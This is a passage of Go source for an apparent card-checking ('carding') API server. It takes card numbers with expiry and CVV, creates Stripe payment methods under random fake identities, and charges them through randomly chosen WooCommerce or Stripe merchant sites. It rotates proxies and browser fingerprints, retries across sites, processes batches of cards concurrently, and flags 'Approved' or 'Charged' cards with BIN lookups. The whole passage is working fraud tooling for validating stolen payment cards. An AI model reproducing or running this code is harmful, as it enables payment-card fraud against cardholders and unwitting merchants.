	return sc, parsed, rawStr, err
}

func parseStripeError(parsed map[string]interface{}, rawStr string) (string, string, bool) {
	if parsed != nil {
		if errObj, ok := parsed["error"].(map[string]interface{}); ok {
			declineCode := strings.TrimSpace(fmt.Sprintf("%v", errObj["decline_code"]))
			code := strings.TrimSpace(fmt.Sprintf("%v", errObj["code"]))
			msg := strings.TrimSpace(fmt.Sprintf("%v", errObj["message"]))
			if declineCode == "<nil>" {
				declineCode = ""
			}
			if code == "<nil>" {
				code = ""
			}
			if msg == "<nil>" {
				msg = ""
			}

			upDecline := strings.ToUpper(declineCode)
			upCode := strings.ToUpper(code)

			switch upDecline {
			case "INSUFFICIENT_FUNDS":
				return "INSUFFICIENT_FUNDS", msg, true
			case "INCORRECT_CVC", "INVALID_CVC":
				return "INCORRECT_CVC", msg, true
			case "DO_NOT_HONOR":
				return "DO_NOT_HONOR", msg, false
			case "EXPIRED_CARD":
				return "EXPIRED_CARD", msg, false
			case "LOST_CARD", "STOLEN_CARD", "PICKUP_CARD":
				return upDecline, msg, false
			case "GENERIC_DECLINE", "CARD_DECLINED":
				return "CARD_DECLINED", msg, false
			}

			switch upCode {
			case "INCORRECT_CVC", "INVALID_CVC":
				return "INCORRECT_CVC", msg, true
			case "EXPIRED_CARD":
				return "EXPIRED_CARD", msg, false
			case "INCORRECT_NUMBER", "INVALID_NUMBER":
				return "INCORRECT_NUMBER", msg, false
			case "API_KEY_EXPIRED", "INVALID_API_KEY":
				return "INVALID_STRIPE_KEY", msg, false
			case "RATE_LIMIT":
				return "THROTTLED", msg, false
			case "CARD_DECLINED":
				return "CARD_DECLINED", msg, false
			}

			if upDecline != "" {
				return upDecline, msg, false
			}
			if upCode != "" {
				return upCode, msg, false
			}
			if msg != "" {
				return msg, msg, false
			}
		}
	}
	if len(rawStr) > 96 {
		rawStr = rawStr[:96]
	}
	if strings.TrimSpace(rawStr) == "" {
		return "CARD_DECLINED", "CARD_DECLINED", false
	}
	return strings.TrimSpace(rawStr), strings.TrimSpace(rawStr), false
}

// submitStoreChargeAJAX submits pm_... to WooCommerce / WordPress Stripe checkout endpoints.
func submitStoreChargeAJAX(client tlsclient.HttpClient, cfg *StripeChargeConfig, pmID, firstName, lastName, email string, addr Address, ua UAProfile, acceptLang string) (bool, bool, string, string, string, string) {
	u, err := url.Parse(cfg.SiteURL)
	if err != nil {
		return false, false, "", "", cfg.Amount, cfg.Currency
	}
	origin := u.Scheme + "://" + u.Host
	endpoints := []string{
		origin + "/?wc-ajax=checkout",
	}
	if cfg.AjaxURL != "" {
		if strings.HasPrefix(cfg.AjaxURL, "http") {
			endpoints = append(endpoints, cfg.AjaxURL)
		} else {
			endpoints = append(endpoints, origin+cfg.AjaxURL)
		}
	}

	for _, ep := range endpoints {
		form := url.Values{}
		form.Set("billing_first_name", firstName)
		form.Set("billing_last_name", lastName)
		form.Set("billing_email", email)
		form.Set("billing_phone", addr.Phone)
		form.Set("billing_address_1", addr.Address1)
		form.Set("billing_city", addr.City)
		form.Set("billing_state", addr.ZoneCode)
		form.Set("billing_postcode", addr.PostalCode)
		form.Set("billing_country", addr.CountryCode)
		form.Set("payment_method", "stripe")
		form.Set("stripe_source", pmID)
		form.Set("wc-stripe-payment-method", pmID)
		if cfg.CheckoutNonce != "" {
			form.Set("woocommerce-process-checkout-nonce", cfg.CheckoutNonce)
			form.Set("_wpnonce", cfg.CheckoutNonce)
		}

		req, reqErr := fhttp.NewRequest("POST", ep, strings.NewReader(form.Encode()))
		if reqErr != nil {
			continue
		}
		req.Header = fhttp.Header{
			"user-agent":       []string{ua.UA},
			"accept":           []string{"application/json, text/javascript, */*; q=0.01"},
			"accept-language":  []string{acceptLang},
			"content-type":     []string{"application/x-www-form-urlencoded; charset=UTF-8"},
			"origin":           []string{origin},
			"referer":          []string{cfg.SiteURL},
			"x-requested-with": []string{"XMLHttpRequest"},
			fhttp.HeaderOrderKey: []string{
				"user-agent", "accept", "accept-language", "content-type",
				"origin", "referer", "x-requested-with",
			},
		}

		ctx, cancel := context.WithTimeout(context.Background(), 12*time.Second)
		req = req.WithContext(ctx)
		resp, doErr := client.Do(req)
		cancel()
		if doErr != nil || resp == nil {
			continue
		}
		rb, _ := io.ReadAll(resp.Body)
		resp.Body.Close()
		rawTxt := string(rb)

		var j map[string]interface{}
		if json.Unmarshal(rb, &j) == nil {
			resStatus := strings.ToLower(fmt.Sprintf("%v", j["result"]))
			redirectURL := fmt.Sprintf("%v", j["redirect"])
			messages := fmt.Sprintf("%v", j["messages"])

			// If WooCommerce returns a confirm-pi redirect URL containing pi_..._secret_..., confirm it directly!
			if m := rePiSecret.FindStringSubmatch(redirectURL); len(m) > 1 {
				piSecret := m[1]
				piID := strings.SplitN(piSecret, "_secret_", 2)[0]
				cForm := url.Values{}
				cForm.Set("payment_method", pmID)
				cForm.Set("client_secret", piSecret)
				cForm.Set("expected_payment_method_type", "card")
				cForm.Set("use_stripe_sdk", "true")
				cForm.Set("key", cfg.PublishableKey)
				cStatus, cResp, cRaw, cErr := stripeFormPOST(client, "https://api.stripe.com/v1/payment_intents/"+piID+"/confirm", cForm, cfg.StripeAccount, ua, acceptLang)
				if cErr == nil && cStatus == 200 && cResp != nil {
					amtOut := cfg.Amount
					currOut := cfg.Currency
					if amt, ok := cResp["amount"].(float64); ok && amt > 0 {
						amtOut = fmt.Sprintf("%.2f", amt/100.0)
					}
					if cur := fmt.Sprintf("%v", cResp["currency"]); cur != "" && cur != "<nil>" {
						currOut = strings.ToUpper(cur)
					}
					st := fmt.Sprintf("%v", cResp["status"])
					if st == "succeeded" {
						return true, true, "ORDER_PLACED", cRaw, amtOut, currOut
					}
					if st == "requires_action" {
						return true, false, "OTP_REQUIRED", cRaw, amtOut, currOut
					}
				}
			}

			if resStatus == "success" {
				if strings.Contains(strings.ToLower(redirectURL), "confirm-pi") || strings.Contains(strings.ToLower(redirectURL), "requires_action") {
					return true, false, "OTP_REQUIRED", rawTxt, cfg.Amount, cfg.Currency
				}
				return true, true, "ORDER_PLACED", rawTxt, cfg.Amount, cfg.Currency
			}
			if messages != "" && messages != "<nil>" {
				cleanMsg := regexp.MustCompile(`<[^>]*>`).ReplaceAllString(messages, " ")
				cleanMsg = strings.Join(strings.Fields(cleanMsg), " ")
				upMsg := strings.ToUpper(cleanMsg)
				if strings.Contains(upMsg, "INSUFFICIENT FUNDS") {
					return true, false, "INSUFFICIENT_FUNDS", rawTxt, cfg.Amount, cfg.Currency
				}
				if strings.Contains(upMsg, "SECURITY CODE") || strings.Contains(upMsg, "CVC") || strings.Contains(upMsg, "CVV") {
					return true, false, "INCORRECT_CVC", rawTxt, cfg.Amount, cfg.Currency
				}
				if strings.Contains(upMsg, "EXPIRED") {
					return false, false, "EXPIRED_CARD", rawTxt, cfg.Amount, cfg.Currency
				}
				if strings.Contains(upMsg, "DECLINED") {
					return false, false, "CARD_DECLINED", rawTxt, cfg.Amount, cfg.Currency
				}
				if cleanMsg != "" && !strings.Contains(upMsg, "SESSION EXPIRED") && !strings.Contains(upMsg, "CART IS EMPTY") {
					if len(cleanMsg) > 96 {
						cleanMsg = cleanMsg[:96]
					}
					return false, false, cleanMsg, rawTxt, cfg.Amount, cfg.Currency
				}
			}
		}
	}
	return false, false, "", "", cfg.Amount, cfg.Currency
}

func processCard(cc, mes, ano, cvv, siteEntry, proxyStr string) CheckResult {
	gateway := "Stripe Charge"
	totalPrice := "0.00"
	currency := "USD"

	ua := pickUAProfile()
	acceptLang := acceptLangs[mrand.Intn(len(acceptLangs))]
	addr := pickAddr(siteEntry)
	firstName, lastName := randomName()
	email := generateEmail(firstName, lastName)

	proxyURL := buildProxyURL(proxyStr)
	client, err := newTLSClient(proxyURL)
	if err != nil && proxyURL != "" {
		client, err = newTLSClient("")
	}
	if err != nil {
		return CheckResult{false, false, "TLS client error: " + err.Error(), err.Error(), gateway, totalPrice, currency}
	}

	cfg, cfgErr := discoverChargeConfig(client, siteEntry, ua, acceptLang)
	if cfgErr != nil && proxyURL != "" {
		if directClient, dErr := newTLSClient(""); dErr == nil {
			if dCfg, dCfgErr := discoverChargeConfig(directClient, siteEntry, ua, acceptLang); dCfgErr == nil {
				client = directClient
				cfg = dCfg
				cfgErr = nil
			}
		}
	}
	if cfgErr != nil || cfg == nil {
		msg := "Stripe Charge config discovery failed"
		if cfgErr != nil {
			msg = cfgErr.Error()
		}
		return CheckResult{false, false, msg, msg, gateway, totalPrice, currency}
	}

	if cfg.Currency != "" {
		currency = cfg.Currency
	}
	if cfg.Amount != "" {
		totalPrice = cfg.Amount
	}

	expMonth := strings.TrimLeft(strings.TrimSpace(mes), "0")
	if expMonth == "" {
		expMonth = "1"
	}
	expYear := strings.TrimSpace(ano)
	if len(expYear) == 2 {
		expYear = "20" + expYear
	}

	// Step 1: Create Stripe PaymentMethod (pm_...)
	pmForm := url.Values{}
	pmForm.Set("type", "card")
	pmForm.Set("card[number]", cc)
	pmForm.Set("card[cvc]", cvv)
	pmForm.Set("card[exp_month]", expMonth)
	pmForm.Set("card[exp_year]", expYear)
	pmForm.Set("billing_details[name]", firstName+" "+lastName)
	pmForm.Set("billing_details[email]", email)
	pmForm.Set("billing_details[address][line1]", addr.Address1)
	pmForm.Set("billing_details[address][city]", addr.City)
	pmForm.Set("billing_details[address][state]", addr.ZoneCode)
	pmForm.Set("billing_details[address][postal_code]", addr.PostalCode)
	pmForm.Set("billing_details[address][country]", addr.CountryCode)
	pmForm.Set("guid", generateGUID())
	pmForm.Set("muid", generateGUID())
	pmForm.Set("sid", generateGUID())
	pmForm.Set("payment_user_agent", "stripe.js/v3")
	pmForm.Set("time_on_page", strconv.Itoa(12000+mrand.Intn(18000)))
	pmForm.Set("key", cfg.PublishableKey)

	pmStatus, pmResp, pmRaw, pmErr := stripeFormPOST(client, "https://api.stripe.com/v1/payment_methods", pmForm, cfg.StripeAccount, ua, acceptLang)
	if pmErr != nil {
		return CheckResult{false, false, "Stripe PM request error: " + pmErr.Error(), pmErr.Error(), gateway, totalPrice, currency}
	}
	if pmStatus != 200 || pmResp == nil || pmResp["id"] == nil {
		code, rawMsg, isLive := parseStripeError(pmResp, pmRaw)
		return CheckResult{isLive, false, code, rawMsg, gateway, totalPrice, currency}
	}

	pmID := fmt.Sprintf("%v", pmResp["id"])

	// Step 2A: Confirm PaymentIntent directly when pi_..._secret_... is available
	if strings.HasPrefix(cfg.ClientSecret, "pi_") && strings.Contains(cfg.ClientSecret, "_secret_") {
		piID := strings.SplitN(cfg.ClientSecret, "_secret_", 2)[0]
		confirmForm := url.Values{}
		confirmForm.Set("payment_method", pmID)
		confirmForm.Set("client_secret", cfg.ClientSecret)
		confirmForm.Set("expected_payment_method_type", "card")
		confirmForm.Set("use_stripe_sdk", "true")
		confirmForm.Set("key", cfg.PublishableKey)

		cStatus, cResp, cRaw, cErr := stripeFormPOST(client, "https://api.stripe.com/v1/payment_intents/"+piID+"/confirm", confirmForm, cfg.StripeAccount, ua, acceptLang)
		if cErr != nil {
			return CheckResult{false, false, "PaymentIntent error: " + cErr.Error(), cErr.Error(), gateway, totalPrice, currency}
		}
		if cStatus == 200 && cResp != nil {
			if amt, ok := cResp["amount"].(float64); ok && amt > 0 {
				totalPrice = fmt.Sprintf("%.2f", amt/100.0)
			}
			if cur := fmt.Sprintf("%v", cResp["currency"]); cur != "" && cur != "<nil>" {
				currency = strings.ToUpper(cur)
			}
			st := fmt.Sprintf("%v", cResp["status"])
			switch st {
			case "succeeded":
				return CheckResult{true, true, "ORDER_PLACED", cRaw, gateway, totalPrice, currency}
			case "requires_action":
				return CheckResult{true, false, "OTP_REQUIRED", cRaw, gateway, totalPrice, currency}
			default:
				return CheckResult{false, false, "PAYMENT_STATUS_" + strings.ToUpper(st), cRaw, gateway, totalPrice, currency}
			}
		}
		code, rawMsg, isLive := parseStripeError(cResp, cRaw)
		return CheckResult{isLive, false, code, rawMsg, gateway, totalPrice, currency}
	}

	// Step 2B: Submit charge through storefront checkout AJAX endpoint (WooCommerce / WordPress Stripe)
	isLive, isCharged, ajaxMsg, ajaxRaw, ajaxPrice, ajaxCurr := submitStoreChargeAJAX(client, cfg, pmID, firstName, lastName, email, addr, ua, acceptLang)
	if ajaxMsg != "" {
		return CheckResult{isLive, isCharged, ajaxMsg, ajaxRaw, gateway, ajaxPrice, ajaxCurr}
	}

	// Strict Charge-only rule: never report false Approved/Charged if no PaymentIntent or checkout charge completed.
	return CheckResult{false, false, "NO_PAYMENT_INTENT_ON_SITE", pmRaw, gateway, totalPrice, currency}
}

// ============================================================================
// BIN Lookup (Multi-Provider Concurrent + Cached)
// ============================================================================

type BINInfo struct {
	Brand   string
	Type    string
	Level   string
	Bank    string
	Country string
	Flag    string
}

var binFallback = BINInfo{"-", "-", "-", "-", "-", ""}

func binLookup(bin string) BINInfo {
	bin = strings.TrimSpace(bin)
	if len(bin) > 6 {
		bin = bin[:6]
	}
	if len(bin) < 6 {
		return binFallback
	}
	if v, ok := binCache.Load(bin); ok {
		return v.(BINInfo)
	}

	stdClient := &http.Client{
		Timeout: 6 * time.Second,
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
			DialContext: (&net.Dialer{
				Timeout: 4 * time.Second,
			}).DialContext,
		},
	}

	type res struct {
		info BINInfo
		ok   bool
	}
	ch := make(chan res, 2)

	go func() {
		resp, err := stdClient.Get("https://bins.antipublic.cc/bins/" + bin)
		if err != nil || resp == nil {
			ch <- res{binFallback, false}
			return
		}
		defer resp.Body.Close()
		if resp.StatusCode != 200 {
			ch <- res{binFallback, false}
			return
		}
		var d map[string]interface{}
		if json.NewDecoder(resp.Body).Decode(&d) != nil {
			ch <- res{binFallback, false}
			return
		}
		brand := orDash(fmt.Sprintf("%v", d["brand"]))
		if brand == "-" {
			ch <- res{binFallback, false}
			return
		}
		ch <- res{BINInfo{
			Brand:   strings.ToUpper(brand),
			Type:    strings.ToUpper(orDash(fmt.Sprintf("%v", d["type"]))),
			Level:   strings.ToUpper(orDash(fmt.Sprintf("%v", d["level"]))),
			Bank:    orDash(fmt.Sprintf("%v", d["bank"])),
			Country: orDash(fmt.Sprintf("%v", d["country_name"])),
			Flag:    orDash(fmt.Sprintf("%v", d["country_flag"])),
		}, true}
	}()

	go func() {
		resp, err := stdClient.Get("https://lookup.binlist.net/" + bin)
		if err != nil || resp == nil {
			ch <- res{binFallback, false}
			return
		}
		defer resp.Body.Close()
		if resp.StatusCode != 200 {
			ch <- res{binFallback, false}
			return
		}
		var d map[string]interface{}
		if json.NewDecoder(resp.Body).Decode(&d) != nil {
			ch <- res{binFallback, false}
			return
		}
		scheme := strings.ToUpper(orDash(fmt.Sprintf("%v", d["scheme"])))
		if scheme == "-" {
			ch <- res{binFallback, false}
			return
		}
		bankName := "-"
		if bk, ok := d["bank"].(map[string]interface{}); ok {
			bankName = orDash(fmt.Sprintf("%v", bk["name"]))
		}
		countryName, flag := "-", ""
		if co, ok := d["country"].(map[string]interface{}); ok {
			countryName = orDash(fmt.Sprintf("%v", co["name"]))
			flag = orDash(fmt.Sprintf("%v", co["emoji"]))
		}
		ch <- res{BINInfo{
			Brand:   scheme,
			Type:    strings.ToUpper(orDash(fmt.Sprintf("%v", d["type"]))),
			Level:   strings.ToUpper(orDash(fmt.Sprintf("%v", d["brand"]))),
			Bank:    bankName,
			Country: countryName,
			Flag:    flag,
		}, true}
	}()

	for i := 0; i < 2; i++ {
		r := <-ch
		if r.ok {
			binCache.Store(bin, r.info)
			return r.info
		}
	}
	return binFallback
}

func orDash(s string) string {
	if s == "" || s == "<nil>" || s == "<NIL>" {
		return "-"
	}
	return s
}

// ============================================================================
// CC Parsing, Site List Loading & HTTP Server Handlers
// ============================================================================

type CCData struct {
	CC, Mes, Ano, CVV string
}

func parseCCString(s string) (CCData, error) {
	parts := strings.Split(strings.TrimSpace(s), "|")
	if len(parts) != 4 {
		return CCData{}, fmt.Errorf("invalid CC format — use: CC|MM|YYYY|CVV")
	}
	return CCData{
		CC:  strings.TrimSpace(parts[0]),
		Mes: strings.TrimSpace(parts[1]),
		Ano: strings.TrimSpace(parts[2]),
		CVV: strings.TrimSpace(parts[3]),
	}, nil
}

func loadSites() []string {
	candidates := []string{"stripe_sites.txt", "sites.txt", "clean_sites.txt"}
	var f *os.File
	var err error
	for _, fn := range candidates {
		f, err = os.Open(fn)
		if err == nil {
			break
		}
	}
	if f == nil {
		log.Println("[api] WARNING: stripe_sites.txt / sites.txt not found")
		return nil
	}
	defer f.Close()

	seen := map[string]bool{}
	var out []string
	scanner := bufio.NewScanner(f)
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		if !strings.HasPrefix(line, "http") {
			line = "https://" + line
		}
		if !seen[line] {
			seen[line] = true
			out = append(out, line)
		}
	}
	return out
}

func sitesSlice() []string {
	v := sitesAtom.Load()
	if v == nil {
		return nil
	}
	return v.([]string)
}

func pickSite() string {
	s := sitesSlice()
	if len(s) == 0 {
		return ""
	}
	// Try up to 8 random picks to skip quarantined sites
	for i := 0; i < 8; i++ {
		cand := s[mrand.Intn(len(s))]
		u, _, _ := parseSiteEntry(cand)
		if !isSiteQuarantined(u) {
			return cand
		}
	}
	return s[mrand.Intn(len(s))]
}

func recoverCheckPanic(ccRaw string, resPtr *CheckResult) {
	if r := recover(); r != nil {
		log.Printf("[panic] cc=%s recovered=%v", ccRaw, r)
		if resPtr != nil {
			*resPtr = CheckResult{false, false, "Internal recovery error", "Internal recovery error", "Stripe Charge", "0.00", "USD"}
		}
	}
}

func jsonResp(w http.ResponseWriter, code int, v interface{}) {
	w.Header().Set("Content-Type", "application/json")
	w.WriteHeader(code)
	_ = json.NewEncoder(w).Encode(v)
}

func buildResult(ccRaw string, res CheckResult, elapsed string) map[string]string {
	priceStr := res.Price
	if priceStr == "" {
		priceStr = "0.00"
	}
	currStr := res.Currency
	if currStr == "" {
		currStr = "USD"
	}
	gateStr := res.Gateway
	if gateStr == "" {
		gateStr = "Stripe Charge"
	}
	isCharged := "False"
	isApproved := "False"
	if res.Charged || res.Response == "ORDER_PLACED" {
		isCharged = "True"
		isApproved = "True"
	} else if res.Success {
		isApproved = "True"
	}

	rawOut := strings.TrimSpace(res.RawResponse)
	if rawOut == "" {
		rawOut = strings.TrimSpace(res.Response)
	}
	if len(rawOut) > 300 {
		rawOut = rawOut[:300]
	}

	return map[string]string{
		"Response":    res.Response,
		"RawResponse": rawOut,
		"CC":          ccRaw,
		"Price":       priceStr + " " + currStr,
		"Gate":        gateStr,
		"Charged":     isCharged,
		"Approved":    isApproved,
		"Time":        elapsed,
	}
}

func isRetryableResult(resp string) bool {
	finals := []string{
		"ORDER_PLACED", "CARD_DECLINED",
		"INSUFFICIENT_FUNDS", "EXPIRED_CARD", "INCORRECT_CVC",
		"OTP_REQUIRED", "INVALID_CARD", "DO_NOT_HONOR", "INCORRECT_NUMBER",
		"LOST_CARD", "STOLEN_CARD", "PICKUP_CARD",
	}
	up := strings.ToUpper(resp)
	for _, f := range finals {
		if strings.Contains(up, f) {
			return false
		}
	}
	retryable := []string{
		"SITE ERROR", "TLS CLIENT", "TIMEOUT", "THROTTLED",
		"NO STRIPE PUBLISHABLE KEY", "INVALID_STRIPE_KEY",
		"NO_PAYMENT_INTENT_ON_SITE", "STRIPE CHARGE CONFIG",
		"REQUEST ERROR", "CONNECTION", "DIAL", "PROXY",
	}
	for _, r := range retryable {
		if strings.Contains(up, r) {
			return true
		}
	}
	return false
}

func handleCheck(w http.ResponseWriter, r *http.Request) {
	select {
	case workerSem <- struct{}{}:
		defer func() { <-workerSem }()
	default:
		jsonResp(w, 503, map[string]string{"error": "at capacity"})
		return
	}
	activeWorkers.Add(1)
	defer activeWorkers.Add(-1)

	rawQS := r.URL.RawQuery
	var ccRaw, proxyStr, siteOverride string
	for _, part := range strings.Split(rawQS, "&") {
		if strings.HasPrefix(part, "proxy=") {
			proxyStr, _ = url.QueryUnescape(part[len("proxy="):])
		} else if strings.HasPrefix(part, "site=") {
			siteOverride, _ = url.QueryUnescape(part[len("site="):])
			siteOverride = strings.TrimSpace(siteOverride)
		} else if ccRaw == "" {
			decoded, _ := url.QueryUnescape(part)
			decoded = strings.TrimSpace(decoded)
			if eqIdx := strings.Index(decoded, "="); eqIdx != -1 {
				pipeIdx := strings.Index(decoded, "|")
				if pipeIdx < 0 || eqIdx < pipeIdx {
					decoded = decoded[eqIdx+1:]
				}
			}
			if strings.Contains(decoded, "|") {
				ccRaw = decoded
			}
		}
	}

	if ccRaw == "" {
		jsonResp(w, 400, map[string]string{"error": "Missing CC. Use: /?CC|MM|YYYY|CVV&proxy=host:port:user:pass"})
		return
	}
	parsed, err := parseCCString(ccRaw)
	if err != nil {
		jsonResp(w, 400, map[string]string{"error": err.Error()})
		return
	}

	site := siteOverride
	if site == "" {
		site = pickSite()
	}
	if site == "" {
		jsonResp(w, 503, map[string]string{"error": "No Stripe Charge sites loaded in stripe_sites.txt / sites.txt"})
		return
	}

	type cardResult struct {
		res  CheckResult
		site string
	}
	done := make(chan cardResult, 1)
	go func() {
		var res CheckResult
		defer recoverCheckPanic(ccRaw, &res)
		usedSite := site
		for attempt := 0; attempt <= maxRetries; attempt++ {
			if attempt > 0 && siteOverride == "" {
				if newSite := pickSite(); newSite != "" && newSite != usedSite {
					usedSite = newSite
				}
			}
			res = processCard(parsed.CC, parsed.Mes, parsed.Ano, parsed.CVV, usedSite, proxyStr)
			recordHostOutcome(usedSite, res.Response, res.Success || res.Charged)
			if !isRetryableResult(res.Response) {
				break
			}
		}
		done <- cardResult{res, usedSite}
	}()

	t0 := time.Now()
	select {
	case cr := <-done:
		elapsed := fmt.Sprintf("%.2fs", time.Since(t0).Seconds())
		result := buildResult(ccRaw, cr.res, elapsed)
		if result["Approved"] == "True" || result["Charged"] == "True" {
			bin := binLookup(parsed.CC[:6])
			result["BIN"] = fmt.Sprintf("%s - %s - %s | %s | %s %s", bin.Brand, bin.Type, bin.Level, bin.Bank, bin.Country, bin.Flag)
		}
		jsonResp(w, 200, result)
	case <-time.After(36 * time.Second):
		jsonResp(w, 504, map[string]string{"error": "card check timeout", "Response": "timeout", "Gate": "Stripe Charge", "Charged": "False", "Approved": "False"})
	}
}

func handleBatch(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonResp(w, 405, map[string]string{"error": "POST only"})
		return
	}
	proxyStr, _ := url.QueryUnescape(r.URL.Query().Get("proxy"))
	r.Body = http.MaxBytesReader(w, r.Body, 64<<20)
	body, err := io.ReadAll(r.Body)
	if err != nil {
		jsonResp(w, 400, map[string]string{"error": "body read: " + err.Error()})
		return
	}
	var ccs []string
	for _, l := range strings.Split(string(body), "\n") {
		l = strings.TrimSpace(l)
		if l != "" && !strings.HasPrefix(l, "#") {
			ccs = append(ccs, l)
		}
	}
	if len(ccs) == 0 {
		jsonResp(w, 400, map[string]string{"error": "No valid CCs in body"})
		return
	}

	w.Header().Set("Content-Type", "application/x-ndjson")
	w.Header().Set("X-Accel-Buffering", "no")
	w.WriteHeader(200)
	flusher, canFlush := w.(http.Flusher)

	concurrency := batchWorkers
	if concurrency > len(ccs) {
		concurrency = len(ccs)
	}
	pool := make(chan struct{}, concurrency)
	results := make(chan []byte, len(ccs))
	var wg sync.WaitGroup

	for _, ccRaw := range ccs {
		wg.Add(1)
		go func(ccLine string) {
			defer wg.Done()
			pool <- struct{}{}
			defer func() { <-pool }()

			parsed, pErr := parseCCString(ccLine)
			if pErr != nil {
				b, _ := json.Marshal(map[string]string{"CC": ccLine, "error": pErr.Error()})
				results <- b
				return
			}
			site := pickSite()
			if site == "" {
				b, _ := json.Marshal(map[string]string{"CC": ccLine, "error": "No Stripe Charge sites loaded"})
				results <- b
				return
			}

			t0 := time.Now()
			usedSite := site
			var res CheckResult
			defer recoverCheckPanic(ccLine, &res)
			for attempt := 0; attempt <= maxRetries; attempt++ {
				if attempt > 0 {
					if ns := pickSite(); ns != "" && ns != usedSite {
						usedSite = ns
					}
				}
				res = processCard(parsed.CC, parsed.Mes, parsed.Ano, parsed.CVV, usedSite, proxyStr)
				recordHostOutcome(usedSite, res.Response, res.Success || res.Charged)
				if !isRetryableResult(res.Response) {
					break
				}
			}
			elapsed := fmt.Sprintf("%.2fs", time.Since(t0).Seconds())
			out := buildResult(ccLine, res, elapsed)
			if out["Approved"] == "True" || out["Charged"] == "True" {
				bin := binLookup(parsed.CC[:6])
				out["BIN"] = fmt.Sprintf("%s - %s - %s | %s | %s %s", bin.Brand, bin.Type, bin.Level, bin.Bank, bin.Country, bin.Flag)
			}
			b, _ := json.Marshal(out)
			results <- b
		}(ccRaw)
	}
	go func() { wg.Wait(); close(results) }()
	for line := range results {
		_, _ = w.Write(line)
		_, _ = w.Write([]byte("\n"))
		if canFlush {
			flusher.Flush()
		}
	}
}

func handleHealth(w http.ResponseWriter, r *http.Request) {
	qCount := 0
	siteQuarantine.Range(func(_, v interface{}) bool {
		if t, ok := v.(time.Time); ok && time.Now().Before(t) {
			qCount++
		}
		return true
	})
	jsonResp(w, 200, map[string]interface{}{
		"status":            "ok",
		"gateway":           "stripe_charge",
		"sites":             len(sitesSlice()),
		"quarantined_sites": qCount,
		"workers_cap":       maxWorkers,
		"workers_busy":      int(activeWorkers.Load()),
	})
}

func handleStats(w http.ResponseWriter, r *http.Request) {
	sc := len(sitesSlice())
	uptimeSec := int64(time.Since(apiStartTime).Seconds())
	cores := runtime.NumCPU()

	var load1, load5, load15 float64
	if raw, err := os.ReadFile("/proc/loadavg"); err == nil {
		fmt.Sscanf(string(raw), "%f %f %f", &load1, &load5, &load15)
	}
	cpuPct := 0.0
	if cores > 0 {
		cpuPct = load1 / float64(cores) * 100
		if cpuPct > 100 {
			cpuPct = 100
		}
	}

	var ramTotalKB, ramFreeKB, ramAvailKB int64
	if raw, err := os.ReadFile("/proc/meminfo"); err == nil {
		for _, line := range strings.SplitN(string(raw), "\n", 30) {
			var key string
			var val int64
			fmt.Sscanf(line, "%s %d", &key, &val)
			switch key {
			case "MemTotal:":
				ramTotalKB = val
			case "MemFree:":
				ramFreeKB = val
			case "MemAvailable:":
				ramAvailKB = val
			}
		}
	}
	ramUsedKB := ramTotalKB - ramAvailKB
	if ramAvailKB == 0 {
		ramUsedKB = ramTotalKB - ramFreeKB
	}

	jsonResp(w, 200, map[string]interface{}{
		"gateway":       "stripe_charge",
		"cpu_pct":       math.Round(cpuPct*10) / 10,
		"cpu_cores":     cores,
		"ram_used_gb":   math.Round(float64(ramUsedKB)/1e6*100) / 100,
		"ram_total_gb":  math.Round(float64(ramTotalKB)/1e6*100) / 100,
		"ram_pct":       math.Round(float64(ramUsedKB)/float64(ramTotalKB)*1000) / 10,
		"load_1m":       math.Round(load1*100) / 100,
		"load_5m":       math.Round(load5*100) / 100,
		"load_15m":      math.Round(load15*100) / 100,
		"uptime_sec":    uptimeSec,
		"active_checks": int(activeWorkers.Load()),
		"workers_cap":   maxWorkers,
		"sites":         sc,
		"goroutines":    runtime.NumGoroutine(),
		"problem_hosts": topProblemHosts(10),
	})
}

func startBackgroundMaintenance() {
	go func() {
		ticker := time.NewTicker(60 * time.Second)
		defer ticker.Stop()
		for range ticker.C {
			if fresh := loadSites(); len(fresh) > 0 {
				sitesMu.Lock()
				sites = fresh
				sitesMu.Unlock()
				sitesAtom.Store(fresh)
			}
			// Sweep expired quarantine entries
			now := time.Now()
			siteQuarantine.Range(func(k, v interface{}) bool {
				if t, ok := v.(time.Time); ok && now.After(t) {
					siteQuarantine.Delete(k)
				}
				return true
			})
		}
	}()
}

func main() {
	raiseNofileLimit()

	if v := os.Getenv("GOMAXPROCS"); v != "" {
		if n, err := strconv.Atoi(v); err == nil && n > 0 {
			runtime.GOMAXPROCS(n)
		} else {
			runtime.GOMAXPROCS(runtime.NumCPU())
		}
	} else {
		runtime.GOMAXPROCS(runtime.NumCPU())
	}

	startBackgroundMaintenance()

	loaded := loadSites()
	sitesMu.Lock()
	sites = loaded
	sitesMu.Unlock()
	sitesAtom.Store(loaded)
	log.Printf("[api] loaded %d Stripe Charge targets into memory cache", len(loaded))

	port := os.Getenv("PORT")
	if port == "" {
		port = "8081"
	}

	mux := http.NewServeMux()
	mux.HandleFunc("/", handleCheck)
	mux.HandleFunc("/batch", handleBatch)
	mux.HandleFunc("/health", handleHealth)
	mux.HandleFunc("/stats", handleStats)
	mux.HandleFunc("/reload", func(w http.ResponseWriter, r *http.Request) {
		reloaded := loadSites()
		sitesMu.Lock()
		sites = reloaded
		sitesMu.Unlock()
		sitesAtom.Store(reloaded)
		// Clear quarantine on manual reload
		siteQuarantine.Range(func(k, _ interface{}) bool {
			siteQuarantine.Delete(k)
			return true
		})
		log.Printf("[api] reloaded %d Stripe Charge targets via /reload", len(reloaded))
		jsonResp(w, 200, map[string]interface{}{
			"status":  "reloaded",
			"gateway": "stripe_charge",
			"sites":   len(reloaded),
		})
	})

	srv := &http.Server{
		Addr:              "0.0.0.0:" + port,
		Handler:           mux,
		ReadHeaderTimeout: 5 * time.Second,
		ReadTimeout:       90 * time.Second,
		WriteTimeout:      0,
		IdleTimeout:       300 * time.Second,
		MaxHeaderBytes:    1 << 20,
	}

	log.Printf("[api] Stripe Charge endpoint listening on :%s | workers=%d batch_concurrency=%d cpus=%d",
		port, maxWorkers, batchWorkers, runtime.NumCPU())
	go func() {
		sigCh := make(chan os.Signal, 1)
		signal.Notify(sigCh, os.Interrupt, syscall.SIGTERM)
		<-sigCh
		ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
		defer cancel()
		_ = srv.Shutdown(ctx)
	}()
	if err := srv.ListenAndServe(); err != nil && err != http.ErrServerClosed {
